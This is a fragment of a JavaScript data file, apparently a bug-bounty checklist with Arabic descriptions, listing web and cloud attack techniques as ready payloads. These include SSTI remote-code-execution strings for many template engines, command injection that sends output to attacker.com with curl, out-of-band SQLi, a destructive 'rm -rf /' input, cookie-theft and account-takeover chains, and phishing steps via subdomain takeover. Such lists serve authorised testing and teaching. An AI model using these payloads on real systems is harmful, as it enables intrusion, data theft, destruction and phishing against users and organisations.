,{id:'recon2',title:'Advanced Recon Techniques',icon:'🔭',color:'#1e3a5f',items:[
{id:'re2_01',name:'Certificate Transparency Logs — Subdomain Discovery',sev:'high',tags:['recon','subdomain','ct-logs'],desc:'اكتشاف subdomains من CT logs',detail:`<ul><li>استخدم: crt.sh, censys, cert-spotter</li><li><code>https://crt.sh/?q=%.target.com</code></li></ul>`},
{id:'re2_02',name:'ASN-based IP Range Discovery',sev:'high',tags:['recon','ip-range'],desc:'اكتشاف IP ranges بتاعة الشركة',detail:`<ul><li>استخدم: <code>whois -h whois.radb.net -- '-i origin AS1234'</code></li><li>Shodan: <code>org:"Company Name"</code></li></ul>`},
{id:'re2_03',name:'Google Dorks — Sensitive Files',sev:'high',tags:['recon','google-dork'],desc:'Google dorks لاكتشاف sensitive files',detail:`<ul><li><code>site:target.com filetype:env</code></li><li><code>site:target.com filetype:sql</code></li><li><code>site:target.com inurl:admin</code></li></ul>`},
{id:'re2_04',name:'Wayback Machine — API Endpoints Discovery',sev:'high',tags:['recon','wayback'],desc:'اكتشاف API endpoints من Wayback Machine',detail:`<ul><li><code>waybackurls target.com | grep api</code></li><li><code>gau target.com | grep api</code></li></ul>`},
{id:'re2_05',name:'GitHub Dorking — API Keys',sev:'critical',tags:['recon','github'],desc:'GitHub dorking لاكتشاف API keys',detail:`<ul><li><code>org:target filename:.env</code></li><li><code>org:target "api_key"</code></li><li><code>org:target "secret_key"</code></li></ul>`},
{id:'re2_07',name:'S3 Bucket Discovery via Permutation',sev:'high',tags:['recon','s3','aws'],desc:'اكتشاف S3 buckets بـ permutation',detail:`<ul><li>جرب: company-dev, company-staging, company-backup</li><li>استخدم: s3scanner, bucket_finder</li></ul>`},
{id:'re2_08',name:'JS File Analysis — Hidden Routes',sev:'high',tags:['recon','js'],desc:'تحليل JS files لاكتشاف hidden routes',detail:`<ul><li>استخدم: LinkFinder, JSParser</li><li>دور على: API endpoints, admin routes, internal URLs</li></ul>`},
{id:'re2_09',name:'CORS Misconfiguration Discovery',sev:'high',tags:['recon','cors'],desc:'اكتشاف CORS misconfigs بشكل automated',detail:`<ul><li>استخدم nuclei templates للـ CORS</li><li>جرب كل الـ subdomains</li></ul>`},
{id:'re2_10',name:'Virtual Host Discovery',sev:'high',tags:['recon','vhost'],desc:'اكتشاف virtual hosts على نفس الـ IP',detail:`<ul><li>استخدم: gobuster vhost, ffuf</li><li>-H 'Host: admin.target.com' على نفس الـ IP</li><li>ممكن تكتشف: internal apps, staging environments</li></ul>`},
{id:'re2_12',name:'Parameter Pollution Discovery',sev:'high',tags:['recon','params'],desc:'اكتشاف hidden parameters',detail:`<ul><li>استخدم Param Miner (Burp extension)</li><li>جرب: Arjun tool للـ parameter discovery</li></ul>`},
{id:'re2_14',name:'Open Redirect Chain Discovery',sev:'high',tags:['recon','open-redirect'],desc:'اكتشاف سلاسل الـ open redirects',detail:`<ul><li>دور على كل الـ redirect parameters</li><li>جرب تستخدمها كـ chain</li></ul>`},
{id:'re2_15',name:'WebSocket Endpoint Discovery',sev:'high',tags:['recon','websocket'],desc:'اكتشاف WebSocket endpoints',detail:`<ul><li>شوف الـ JS files للـ WebSocket URLs</li><li>دور على: ws://, wss://</li></ul>`}
]}
,{id:'cloudmisc',title:'Cloud Misconfigurations — Extended',icon:'☁️',color:'#075985',items:[
{id:'cm01',name:'AWS — STS Assume Role — Lateral Movement',sev:'critical',tags:['aws','iam','lateral-movement'],desc:'استخدام STS لـ lateral movement',detail:`<ul><li><code>aws sts assume-role --role-arn arn:aws:iam::123:role/target</code></li><li>دور على roles بـ weak trust policies</li></ul>`},
{id:'cm02',name:'AWS — ECR Registry — Public Images',sev:'high',tags:['aws','ecr','docker'],desc:'ECR registries public بتحتوي على sensitive data',detail:`<ul><li><code>aws ecr describe-repositories --no-sign-request</code></li><li>Docker images ممكن تحتوي على: credentials, configs, source code</li></ul>`},
{id:'cm03',name:'AWS — SSM Parameter Store — Exposed Secrets',sev:'critical',tags:['aws','ssm','secrets'],desc:'SSM Parameter Store accessible',detail:`<ul><li><code>aws ssm get-parameters --names /app/db/password</code></li><li>يحتاج SSM:GetParameter permission</li></ul>`},
{id:'cm04',name:'AWS — Secrets Manager — Exposed',sev:'critical',tags:['aws','secrets-manager'],desc:'AWS Secrets Manager accessible',detail:`<ul><li><code>aws secretsmanager get-secret-value --secret-id /prod/db</code></li></ul>`},
{id:'cm05',name:'GCP — BigQuery — Public Dataset',sev:'high',tags:['gcp','bigquery'],desc:'BigQuery dataset public',detail:`<ul><li><code>bq ls --project_id=target-project</code></li><li><code>bq query 'SELECT * FROM dataset.users'</code></li></ul>`},
{id:'cm06',name:'Azure — Blob Storage — Public Access',sev:'critical',tags:['azure','storage','blob'],desc:'Azure Blob Storage public access',detail:`<ul><li><code>https://account.blob.core.windows.net/container/</code></li><li><code>?restype=container&comp=list</code></li></ul>`},
{id:'cm07',name:'Kubernetes — Exposed Dashboard',sev:'critical',tags:['kubernetes','dashboard'],desc:'Kubernetes Dashboard بدون auth',detail:`<ul><li><code>https://target.com:8001/api/v1/namespaces/kube-system/services/https:kubernetes-dashboard:/proxy/</code></li></ul>`},
{id:'cm08',name:'GitLab — Personal Access Token in Error',sev:'high',tags:['gitlab','secrets'],desc:'GitLab بيكشف tokens في الـ errors',detail:`<ul><li>بعض الـ GitLab errors بتحتوي على internal tokens</li></ul>`},
{id:'cm09',name:'Jenkins — Script Console Exposed',sev:'critical',tags:['jenkins','rce'],desc:'Jenkins Script Console accessible',detail:`<ul><li><code>/script</code> → Groovy console = RCE</li><li><code>println "id".execute().text</code></li></ul>`},
{id:'cm10',name:'GitLab — Personal Access Token in Error',sev:'high',tags:['gitlab','secrets'],desc:'GitLab بيكشف tokens في الـ errors',detail:`<ul><li>بعض الـ GitLab errors بتحتوي على internal tokens</li></ul>`},
{id:'cm11',name:'Grafana — Anonymous Access',sev:'high',tags:['grafana','auth'],desc:'Grafana accessible بدون auth',detail:`<ul><li><code>https://target.com:3000</code></li><li>Anonymous access enabled = ممكن تشوف dashboards</li></ul>`},
{id:'cm12',name:'Kibana — Unauthenticated Access',sev:'high',tags:['kibana','elasticsearch'],desc:'Kibana accessible بدون auth',detail:`<ul><li><code>https://target.com:5601</code></li><li>بيكشف كل الـ Elasticsearch data</li></ul>`},
{id:'cm13',name:'Prometheus — Metrics Endpoint Exposed',sev:'high',tags:['prometheus','info-disclosure'],desc:'Prometheus metrics endpoint accessible',detail:`<ul><li><code>/metrics</code> endpoint</li><li>بيكشف: service names, internal IPs, credentials في labels</li></ul>`},
{id:'cm14',name:'HashiCorp Vault — Exposed',sev:'critical',tags:['vault','secrets'],desc:'HashiCorp Vault accessible بدون auth',detail:`<ul><li><code>https://target.com:8200/v1/sys/seal-status</code></li><li>جرب: الـ default root token</li></ul>`},
{id:'cm15',name:'ArgoCD — Exposed Dashboard',sev:'critical',tags:['argocd','k8s'],desc:'ArgoCD Dashboard بدون auth',detail:`<ul><li><code>https://target.com</code> ArgoCD default port</li><li>Anonymous access = ممكن تـ deploy malicious apps</li></ul>`}
]}
,{id:'ssti',title:'SSTI — All Template Engines',icon:'🔮',color:'#991b1b',items:[
{id:'ssti01',name:'SSTI — Detection Polyglot',sev:'high',tags:['ssti','detection'],desc:'Polyglot payload يكتشف أي template engine',detail:`<ul><li><code>&#36;{{<%[%'"}}%\.</code></li><li>هذا الـ payload يسبب errors في أغلب الـ engines</li></ul>`},
{id:'ssti02',name:'SSTI — Jinja2 RCE',sev:'critical',tags:['ssti','python','rce'],desc:'Jinja2 SSTI → code execution',detail:`<ul><li><code>{{''.__class__.mro()[1].__subclasses__()}}</code></li><li><code>{{config.__class__.__init__.__globals__['os'].popen('id').read()}}</code></li></ul>`},
{id:'ssti03',name:'SSTI — Twig RCE',sev:'critical',tags:['ssti','php','rce'],desc:'Twig SSTI → code execution',detail:`<ul><li><code>{{_self.env.registerUndefinedFilterCallback("exec")}}</code></li><li><code>{{_self.env.getFilter("id")}}</code></li></ul>`},
{id:'ssti04',name:'SSTI — Smarty RCE',sev:'critical',tags:['ssti','php','rce'],desc:'Smarty SSTI → code execution',detail:`<ul><li><code>{php}echo 'id';{/php}</code></li></ul>`},
{id:'ssti05',name:'SSTI — Pebble RCE',sev:'critical',tags:['ssti','java','rce'],desc:'Pebble SSTI → code execution',detail:`<ul><li><code>{% for x in (1).class.forName("java.lang.Runtime") %}</code></li></ul>`},
{id:'ssti06',name:'SSTI — FreeMarker RCE',sev:'critical',tags:['ssti','java','rce'],desc:'FreeMarker SSTI → code execution',detail:`<ul><li><code>&#36;{"freemarker.template.utility.Execute"?new()("id")}</code></li></ul>`},
{id:'ssti07',name:'SSTI — Velocity RCE',sev:'critical',tags:['ssti','java','rce'],desc:'Velocity SSTI → code execution',detail:`<ul><li><code>#set($x='') $x.class.forName('java.lang.Runtime')</code></li></ul>`},
{id:'ssti08',name:'SSTI — Mako RCE',sev:'critical',tags:['ssti','python','rce'],desc:'Mako SSTI → code execution',detail:`<ul><li><code>&#36;{''.join(c for c in __import__('os').popen('id').read())}</code></li></ul>`},
{id:'ssti09',name:'SSTI — ERB (Ruby) RCE',sev:'critical',tags:['ssti','ruby','rce'],desc:'ERB SSTI → code execution',detail:`<ul><li><code><%= system('id') %></code></li></ul>`},
{id:'ssti10',name:'SSTI — Groovy RCE',sev:'critical',tags:['ssti','groovy','rce'],desc:'Groovy SSTI → code execution',detail:`<ul><li><code>&#36;{'id'.execute().text}</code></li></ul>`}
]}
,{id:'ato_chains',title:'ATO Chain Attacks',icon:'🎯',color:'#9f1239',items:[
{id:'atoc01',name:'ATO Chain — Password Reset Poisoning → Token Steal → Login',sev:'critical',tags:['ato','chain','password-reset'],desc:'سلسلة كاملة من Host Header Poisoning لـ ATO',detail:`<ul><li>Host header poisoning → reset link للأتاكر</li><li>الأتاكر بيستخدم الـ token → يغير الباسورد → يسجل دخول</li></ul>`},
{id:'atoc02',name:'ATO Chain — SSRF → Internal Auth Service → ATO',sev:'critical',tags:['ato','chain','ssrf'],desc:'SSRF للوصول لـ internal auth service',detail:`<ul><li>SSRF على internal auth endpoint</li><li>الحصول على session token أو reset بدون validation</li></ul>`},
{id:'atoc03',name:'ATO Chain — XSS → Cookie Theft → Session Hijack',sev:'critical',tags:['ato','chain','xss','session'],desc:'XSS لسرقة session cookie',detail:`<ul><li>Stored XSS → fetch cookie → ابعتها للأتاكر</li><li>الأتاكر بيستخدم الـ cookie = session hijack</li></ul>`},
{id:'atoc04',name:'ATO Chain — SQLi → User Table → Password Hash → Crack',sev:'critical',tags:['ato','chain','sqli','password'],desc:'SQLi → استخراج password hashes → crack → login',detail:`<ul><li>SQLi → UNION SELECT password FROM users</li><li>استخدم hashcat لـ crack الـ hashes</li></ul>`},
{id:'atoc05',name:'ATO Chain — Subdomain Takeover → Phishing → Credential Theft',sev:'critical',tags:['ato','chain','subdomain','phishing'],desc:'Subdomain takeover لـ phishing campaign',detail:`<ul><li>خذ control على login.target.com</li><li>اعمل phishing page مطابقة</li><li>اجمع credentials</li></ul>`},
{id:'atoc06',name:'ATO Chain — IDOR → Disable 2FA → Password Reset → ATO',sev:'critical',tags:['ato','chain','idor','2fa'],desc:'سلسلة IDOR لـ ATO',detail:`<ul><li>IDOR: PUT /users/victim/2fa {enabled:false}</li><li>Password reset عادي = ATO</li></ul>`},
{id:'atoc07',name:'ATO Chain — OAuth Pre-hijack → Merge → ATO',sev:'critical',tags:['ato','chain','oauth'],desc:'Pre-hijacking + OAuth merge',detail:`<ul><li>سجل بإيميل الـ victim (unverified) → victim يسجل بـ OAuth → merge = ATO</li></ul>`},
{id:'atoc08',name:'ATO Chain — Race Condition → Account State Confusion',sev:'critical',tags:['ato','chain','race-condition'],desc:'Race condition على الـ account state',detail:`<ul><li>ابعت: change email + reset password في نفس الوقت</li><li>الـ app ممكن يكون في inconsistent state</li></ul>`},
{id:'atoc09',name:'ATO Chain — SAML Bypass → Admin Access → Create Backdoor',sev:'critical',tags:['ato','chain','saml','privesc'],desc:'SAML bypass للحصول على admin access',detail:`<ul><li>SAML manipulation → admin account</li><li>Create backdoor admin account</li></ul>`},
{id:'atoc10',name:'ATO Chain — Dangling Markup → Token → ATO',sev:'critical',tags:['ato','chain','dangling-markup'],desc:'Dangling markup في email لسرقة token',detail:`<ul><li>حقن في name field → token leak في email → ATO</li></ul>`},
{id:'atoc11',name:'ATO Chain — JWT Algorithm Confusion → Admin Token → ATO',sev:'critical',tags:['ato','chain','jwt'],desc:'JWT algorithm confusion للحصول على admin token',detail:`<ul><li>RS256 → HS256 confusion → sign بالـ public key → role:admin</li></ul>`},
{id:'atoc12',name:'ATO Chain — Cache Poisoning → XSS → Cookie Theft → ATO',sev:'critical',tags:['ato','chain','cache','xss','ato'],desc:'Cache poisoning → mass XSS → cookie theft',detail:`<ul><li>Host header injection → XSS payload في cache → visitors بيتنفذ عندهم الـ XSS → cookie theft</li></ul>`}
]}
,{id:'inj2',title:'Injection — Advanced Scenarios',icon:'💣',color:'#7f1d1d',items:[
{id:'inj2_01',name:'SQL Injection — Time-based Blind',sev:'high',tags:['sqli','blind','time-based'],desc:'Blind SQLi باستخدام time delays',detail:`<ul><li>MySQL: <code>' AND SLEEP(5)--</code></li><li>MSSQL: <code>' WAITFOR DELAY '0:0:5'--</code></li><li>PostgreSQL: <code>'; SELECT pg_sleep(5)--</code></li></ul>`},
{id:'inj2_02',name:'SQL Injection — Boolean-based Blind',sev:'high',tags:['sqli','blind','boolean'],desc:'Blind SQLi باستخدام boolean conditions',detail:`<ul><li><code>' AND 1=1--</code> (true)</li><li><code>' AND 1=2--</code> (false)</li><li>استخدم sqlmap --technique=B</li></ul>`},
{id:'inj2_03',name:'SQL Injection — Out-of-Band via DNS',sev:'high',tags:['sqli','oob','dns'],desc:'OOB SQLi عبر DNS lookup',detail:`<ul><li>MySQL: <code>LOAD_FILE(CONCAT('\\\\',@@version,'.attacker.com\\a'))</code></li><li>استخدم interactsh</li></ul>`},
{id:'inj2_04',name:'NoSQL Injection — Operator Injection',sev:'critical',tags:['nosql','injection'],desc:'حقن NoSQL operators في URL params',detail:`<ul><li><code>?price[$gt]=0</code></li><li><code>?username[$regex]=.*</code></li><li><code>?id[$ne]=invalid</code></li></ul>`},
{id:'inj2_05',name:'NoSQL Injection — JavaScript Injection',sev:'critical',tags:['nosql','injection','js'],desc:'حقن JavaScript في MongoDB $where',detail:`<ul><li><code>{"$where":"sleep(5000)"}</code></li><li><code>{"$where":"this.password.match(/.*/)"}</code></li></ul>`},
{id:'inj2_06',name:'LDAP Injection — Full Bypass',sev:'critical',tags:['ldap','injection','ato'],desc:'Full LDAP injection bypass',detail:`<ul><li>Username: <code>*)(|(password=*))</code></li><li>Password: anything</li><li>Result: logs in as first user in directory</li></ul>`},
{id:'inj2_07',name:'Command Injection — Blind',sev:'critical',tags:['cmdi','blind','oob'],desc:'Blind command injection',detail:`<ul><li><code>; nslookup attacker.com</code></li><li><code>'curl http://attacker.com/$(id)'</code></li><li>استخدم interactsh للـ OOB</li></ul>`},
{id:'inj2_08',name:'Command Injection — via Filename',sev:'critical',tags:['cmdi','file-upload'],desc:'Command injection في الـ filename',detail:`<ul><li>ارفع ملف اسمه: <code>; id #.jpg</code></li><li>بعض الـ servers بتنفذ الـ filename</li></ul>`},
{id:'inj2_09',name:'Code Injection — PHP',sev:'critical',tags:['code-injection','php','rce'],desc:'Code injection في PHP',detail:`<ul><li><code>eval(base64_decode('base64_payload'))</code></li><li>لو الـ app بيعمل eval على user input</li></ul>`},
{id:'inj2_10',name:'Code Injection — Python eval()',sev:'critical',tags:['code-injection','python','rce'],desc:'Code injection في Python eval()',detail:`<ul><li><code>__import__('os').system('id')</code></li><li>لو الـ app بيعمل eval على user input</li></ul>`},
{id:'inj2_11',name:'SSTI via User Agent Header',sev:'high',tags:['ssti','headers'],desc:'SSTI في User-Agent header',detail:`<ul><li>بعض الـ apps بتـ render الـ User-Agent في templates</li><li>ابعت: <code>User-Agent: {{7*7}}</code></li></ul>`},
{id:'inj2_12',name:'XSS via SVG Filter',sev:'high',tags:['xss','svg','bypass'],desc:'XSS عبر SVG filter elements',detail:`<ul><li><code>&lt;svg&gt;&lt;filter id=x&gt;&lt;feDisplacementMap in=SourceGraphic scale=1&gt;&lt;feFuncR type=gamma amplitude=1 exponent=1 offset="&lt;/feFuncR&gt;&lt;script&gt;alert(1)&lt;/script&gt;"/&gt;&lt;/feDisplacementMap&gt;&lt;/filter&gt;&lt;/svg&gt;</code></li></ul>`},
{id:'inj2_13',name:'Prototype Pollution via JSON Merge',sev:'critical',tags:['prototype-pollution','json'],desc:'Prototype pollution عبر JSON merge',detail:`<ul><li><code>{"__proto__":{"admin":true}}</code></li><li><code>{"constructor":{"prototype":{"admin":true}}}</code></li></ul>`},
{id:'inj2_14',name:'Mass Assignment via JSON Body',sev:'high',tags:['mass-assignment','api'],desc:'Mass assignment عبر JSON body',detail:`<ul><li>الـ API بتقبل extra fields في الـ body</li><li><code>{"name":"x","role":"admin","verified":true}</code></li></ul>`},
{id:'inj2_15',name:'HTML5 Injection via Formaction',sev:'high',tags:['xss','html5'],desc:'استخدام HTML5 formaction لـ form hijacking',detail:`<ul><li><code>&lt;button form=x formaction=https://evil.com&gt;</code></li><li>لو ممكن حقن في page مع form</li></ul>`}
]}
,{id:'race2',title:'Race Conditions — Advanced',icon:'🏎️',color:'#0c4a6e',items:[
{id:'rc2_01',name:'Race Condition — Signup Bonus Double Claim',sev:'high',tags:['race-condition','financial'],desc:'Signup bonus بيتدفع مرتين بـ race condition',detail:`<ul><li>ابعت 2 signup requests في parallel</li><li>بعض الـ apps بتديك bonus على كل successful signup</li></ul>`},
{id:'rc2_02',name:'Race Condition — Email Verification Expiry Bypass',sev:'high',tags:['race-condition','email-verification'],desc:'تجاوز expiry على verification tokens بـ race',detail:`<ul><li>ابعت verification request بـ expired token في parallel مع re-send</li><li>الـ window بين الـ check والـ send</li></ul>`},
{id:'rc2_03',name:'Race Condition — Parallel Password Reset',sev:'high',tags:['race-condition','password-reset'],desc:'طلب multiple reset tokens في نفس الوقت',detail:`<ul><li>الـ previous token ممكن ما يتلغاش لو الـ request racing</li></ul>`},
{id:'rc2_04',name:'Race Condition — Order Total Manipulation',sev:'critical',tags:['race-condition','financial'],desc:'Race condition على حساب الـ order total',detail:`<ul><li>أضف items للـ cart في parallel مع الـ checkout</li><li>الـ total بيتحسب مرة بس</li></ul>`},
{id:'rc2_05',name:'Race Condition — Admin Action During Processing',sev:'critical',tags:['race-condition','admin'],desc:'تنفيذ admin action أثناء processing',detail:`<ul><li>Admin action + regular user action في نفس الوقت</li><li>ممكن يـ bypass security checks</li></ul>`},
{id:'rc2_07',name:'Race Condition — Token Refresh',sev:'high',tags:['race-condition','jwt','token'],desc:'Race condition على token refresh',detail:`<ul><li>ابعت 2 refresh requests في parallel</li><li>الـ server ممكن يعطي 2 valid tokens من نفس الـ refresh token</li></ul>`},
{id:'rc2_08',name:'Race Condition — Concurrent Cart Updates',sev:'high',tags:['race-condition','financial'],desc:'Race condition على cart updates',detail:`<ul><li>أضف item وامسحه في نفس الوقت</li><li>الـ cart ممكن يكون في inconsistent state</li></ul>`},
{id:'rc2_09',name:'Race Condition — Subscription Check Bypass',sev:'critical',tags:['race-condition','subscription'],desc:'تجاوز subscription check بـ race condition',detail:`<ul><li>upgrade + use premium feature في parallel</li><li>الـ check بيحصل قبل الـ upgrade يكتمل</li></ul>`},
{id:'rc2_10',name:'Race Condition — Authentication State',sev:'critical',tags:['race-condition','auth'],desc:'Race condition على الـ authentication state',detail:`<ul><li>login + logout في نفس الوقت</li><li>الـ app ممكن يبقى في inconsistent auth state</li></ul>`}
]}
,{id:'social',title:'App-Level Social Engineering',icon:'🎭',color:'#7e22ce',items:[
{id:'so01',name:'Homograph Attack — Unicode Domain',sev:'high',tags:['social','phishing','unicode'],desc:'استخدام Unicode domains مشابهة للـ target',detail:`<ul><li>аpple.com (Cyrillic а) بدل apple.com</li><li>ggoogle.com, paypa1.com</li></ul>`},
{id:'so02',name:'Email Spoofing via Weak SPF',sev:'high',tags:['social','email','spoofing'],desc:'إرسال emails بنفس domain الـ target',detail:`<ul><li>SPF مش strict = ممكن تـ spoof</li><li>['DMARC policy = none = لا action على spoof']</li></ul>`},
{id:'so03',name:'Subdomain Takeover → Phishing Emails',sev:'critical',tags:['social','phishing','subdomain'],desc:'استخدام subdomain مسرق لـ phishing emails',detail:`<ul><li>خذ control على sub.target.com</li><li>ابعت emails من info@sub.target.com</li><li>الـ victim يثق لأن الـ domain اصلي</li></ul>`},
{id:'so05',name:'Clickjacking on Login Page',sev:'high',tags:['social','clickjacking'],desc:'Clickjacking لسرقة credentials',detail:`<ul><li>iframe على صفحة login</li><li>decoy content تخلي الـ victim يكتب credentials في الـ iframe</li></ul>`}]}
,{id:'cj2',title:'Clickjacking — Extended Scenarios',icon:'🖱️',color:'#a21caf',items:[
{id:'cj2_01',name:'Clickjacking — Disable 2FA',sev:'critical',tags:['clickjacking','2fa','ato'],desc:'Clickjacking على صفحة disable 2FA',detail:`<ul><li>iframe على /settings/security</li><li>victim بيضغط زرار disable 2FA بدون ما يعرف</li><li>= 2FA معطلة → password reset = ATO</li></ul>`},
{id:'cj2_02',name:'Clickjacking — Grant OAuth Permissions',sev:'critical',tags:['clickjacking','oauth'],desc:'Clickjacking على OAuth consent screen',detail:`<ul><li>iframe على الـ OAuth consent page</li><li>victim بيوافق على permissions بدون ما يعرف</li></ul>`},
{id:'cj2_03',name:'Clickjacking — Delete Account',sev:'high',tags:['clickjacking','account-deletion'],desc:'Clickjacking على زرار delete account',detail:`<ul><li>iframe على /settings/delete-account</li><li>decoy: زرار claim prize</li></ul>`},
{id:'cj2_04',name:'Clickjacking — Transfer Money',sev:'critical',tags:['clickjacking','financial'],desc:'Clickjacking على transfer form',detail:`<ul><li>iframe على صفحة transfer</li><li>victim بيكمل الـ form بدون ما يعرف</li></ul>`},
{id:'cj2_05',name:'Clickjacking — Change Password Page',sev:'high',tags:['clickjacking','password'],desc:'Clickjacking على change password بدون current password',detail:`<ul><li>لو مش بتطلب الـ current password</li><li>iframe + decoy = victim بيحط password جديد</li></ul>`},
{id:'cj2_06',name:'Clickjacking — Add Attacker Email',sev:'critical',tags:['clickjacking','email','ato'],desc:'Clickjacking على add secondary email',detail:`<ul><li>victim بيضيف email الأتاكر كـ secondary</li><li>الأتاكر يعمل password reset = ATO</li></ul>`},
{id:'cj2_07',name:'Clickjacking — API Key Generation',sev:'high',tags:['clickjacking','api-key'],desc:'Clickjacking على generate API key',detail:`<ul><li>victim بيولد API key والأتاكر يعرف الـ key</li></ul>`},
{id:'cj2_09',name:'Clickjacking — Keystroke Capture via iframe',sev:'high',tags:['clickjacking','keylogger'],desc:'استخدام iframe لـ keystroke capture',detail:`<ul><li>iframe على login form</li><li>victim يكتب credentials والأتاكر يقرأها عبر JS</li></ul>`}]}
,{id:'emailsec',title:'Email Security Attacks',icon:'📨',color:'#1d4ed8',items:[
{id:'em2_01',name:'Email — SPF Bypass via Authorized Sender',sev:'high',tags:['email','spf','bypass'],desc:'استخدام authorized sender لـ spoofing',detail:`<ul><li>لو في shared email service في الـ SPF</li><li>ممكن تبعت emails من نفس الـ service</li></ul>`},
{id:'em2_02',name:'Email — DKIM Replay Attack',sev:'high',tags:['email','dkim','replay'],desc:'إعادة استخدام DKIM signature',detail:`<ul><li>DKIM signature صالحة = ممكن تتعاد</li><li>حتى لو الـ content اتغير</li></ul>`},
{id:'em2_03',name:'Email — DMARC None Policy Abuse',sev:'high',tags:['email','dmarc','spoofing'],desc:'DMARC policy=none = لا enforcement',detail:`<ul><li><code>v=DMARC1; p=none</code></li><li>= مفيش action على spoof</li></ul>`},
{id:'em2_04',name:'Email — Subdomain Spoofing',sev:'high',tags:['email','spoofing','subdomain'],desc:'Spoof emails من subdomains',detail:`<ul><li>SPF على target.com بس مش على sub.target.com</li><li>ابعت من user@sub.target.com</li></ul>`},
{id:'em2_05',name:'Email — HTML Injection in Notifications',sev:'high',tags:['email','html-injection'],desc:'HTML injection في notification emails',detail:`<ul><li>لو الـ user input بيتحط في email بدون encoding</li><li>حقن: links, buttons, forms</li></ul>`},
{id:'em2_06',name:'Email — Phishing via Legitimate Domain',sev:'high',tags:['email','phishing'],desc:'Phishing باستخدام legitimate domain',detail:`<ul><li>Open redirect في target.com</li><li>ابعت: target.com/redirect?url=evil.com/login</li></ul>`},
{id:'em2_07',name:'Email — Token Leakage via Image Tracking',sev:'high',tags:['email','token-leakage'],desc:'Token leak عبر tracking pixels في email',detail:`<ul><li>Reset/magic link tokens في URLs بتتسرب عبر email tracking</li></ul>`},
,
{id:'em2_10',name:'Email — Rate Limit on Password Reset Bypass',sev:'medium',tags:['email','rate-limit'],desc:'Bypass rate limit على reset emails',detail:`<ul><li>استخدم: different cases, plus tags</li><li>user@gmail.com, User@gmail.com, user+1@gmail.com</li></ul>`}
]}
,{id:'authz',title:'Authorization Bypass — Deep Dive',icon:'🚫',color:'#b91c1c',items:[
{id:'az01',name:'Authorization — Insecure Direct State in URL',sev:'high',tags:['authorization','bac'],desc:'الـ authorization state في URL parameters',detail:`<ul><li><code>?admin=false</code> → غير لـ <code>?admin=true</code></li><li><code>?role=user</code> → <code>?role=admin</code></li></ul>`},
{id:'az02',name:'Authorization — Cookie-based Role Bypass',sev:'critical',tags:['authorization','cookie'],desc:'الـ role في cookie وممكن يتعدل',detail:`<ul><li><code>Cookie: user_type=basic</code> → <code>user_type=premium</code></li></ul>`},
{id:'az03',name:'Authorization — JWT Role Claim Manipulation',sev:'critical',tags:['authorization','jwt'],desc:'تغيير الـ role في JWT claim',detail:`<ul><li>decode → <code>"role":"admin"</code> → إعادة توقيع</li></ul>`},
{id:'az04',name:'Authorization — Referrer-based Access Control',sev:'high',tags:['authorization','referrer'],desc:'Access control بيعتمد على Referer header',detail:`<ul><li>الـ endpoint بيتحقق إنك جاي من /admin</li><li>ابعت: <code>Referer: https://target.com/admin</code></li></ul>`},
{id:'az05',name:'Authorization — User-Agent Based Restriction',sev:'high',tags:['authorization','user-agent'],desc:'Access control بيعتمد على User-Agent',detail:`<ul><li>غير الـ User-Agent لـ: Googlebot, InternalMonitor</li><li>بعض الـ endpoints بتتاح فقط لـ specific agents</li></ul>`},
{id:'az06',name:'Authorization — API Version Downgrade',sev:'critical',tags:['authorization','api','versioning'],desc:'الـ API v1 بدون authorization checks',detail:`<ul><li><code>/api/v2/admin/users</code> محمية</li><li><code>/api/v1/admin/users</code> مش محمية</li></ul>`},
{id:'az07',name:'Authorization — Wildcard Permission Abuse',sev:'high',tags:['authorization','permissions'],desc:'Wildcard permissions تسمح بـ over-access',detail:`<ul><li><code>resource: *</code> في الـ permissions</li><li>= access لكل الـ resources</li></ul>`},
{id:'az08',name:'Authorization — Tenant ID in JWT Ignored',sev:'critical',tags:['authorization','multi-tenancy','jwt'],desc:'الـ app بيتجاهل tenant_id في الـ JWT',detail:`<ul><li>جرب تغيير tenant_id في الـ JWT payload</li><li>لو الـ server مش بيتحقق = cross-tenant access</li></ul>`},
{id:'az09',name:'Authorization — Time-based Access Control Bypass',sev:'high',tags:['authorization','timing'],desc:'Access control بيعتمد على الوقت',detail:`<ul><li>بعض الـ features accessible بس في ساعات معينة</li><li>جرب في أوقات مختلفة</li></ul>`},
{id:'az10',name:'Authorization — Indirect Object via Hash',sev:'high',tags:['authorization','idor','hash'],desc:'الـ resource accessible بـ hash بس مش بيتتحقق من ownership',detail:`<ul><li>لو تعرفت على الـ hash من مكان تاني</li><li>تقدر تـ access الـ resource</li></ul>`},
{id:'az11',name:'Authorization — Scope Mismatch in Microservices',sev:'critical',tags:['authorization','microservices'],desc:'الـ microservices مش بيتحققوا من الـ scope',detail:`<ul><li>الـ API gateway بيتحقق من الـ scope</li><li>الـ internal service مش بيتحقق</li></ul>`},
{id:'az12',name:'Authorization — Missing Object Ownership Check',sev:'critical',tags:['authorization','idor'],desc:'الـ server بيتحقق من الـ auth بس مش من الـ ownership',detail:`<ul><li>مثال: أي authenticated user يوصل لأي resource</li></ul>`}
]}
,{id:'inputval',title:'Input Validation Flaws',icon:'✏️',color:'#0f766e',items:[
{id:'iv01',name:'Integer Overflow in Age/Size Fields',sev:'high',tags:['input-validation','integer-overflow'],desc:'Integer overflow في numeric fields',detail:`<ul><li>جرب: <code>999999999999999999</code></li><li>جرب: <code>-1</code></li><li>جرب: <code>2147483648</code> (Int32 max+1)</li></ul>`},
{id:'iv02',name:'Special Characters in Username',sev:'high',tags:['input-validation','xss','sqli'],desc:'Special characters في username field',detail:`<ul><li>جرب: <code>admin'--</code></li><li>جرب: <code>&lt;script&gt;alert(1)&lt;/script&gt;</code></li><li>جرب: <code>../../../etc/passwd</code></li></ul>`},
{id:'iv03',name:'File Extension Bypass',sev:'high',tags:['input-validation','file-upload'],desc:'تجاوز file extension validation',detail:`<ul><li>جرب: <code>file.php.jpg</code></li><li>جرب: <code>file.php%00.jpg</code></li><li>جرب: <code>file.PhP</code> (case)</li></ul>`},
{id:'iv04',name:'Email Format Bypass',sev:'medium',tags:['input-validation','email'],desc:'تجاوز email format validation',detail:`<ul><li>جرب: <code>user+admin@target.com</code></li><li>جرب: <code>user@target.com@evil.com</code></li><li>جرب: <code>"user@admin"@target.com</code></li></ul>`},
{id:'iv05',name:'Phone Number Injection',sev:'high',tags:['input-validation','injection'],desc:'حقن في phone number field',detail:`<ul><li>جرب: <code>+1; rm -rf /</code></li><li>جرب: <code>+1' OR '1'='1</code></li></ul>`},
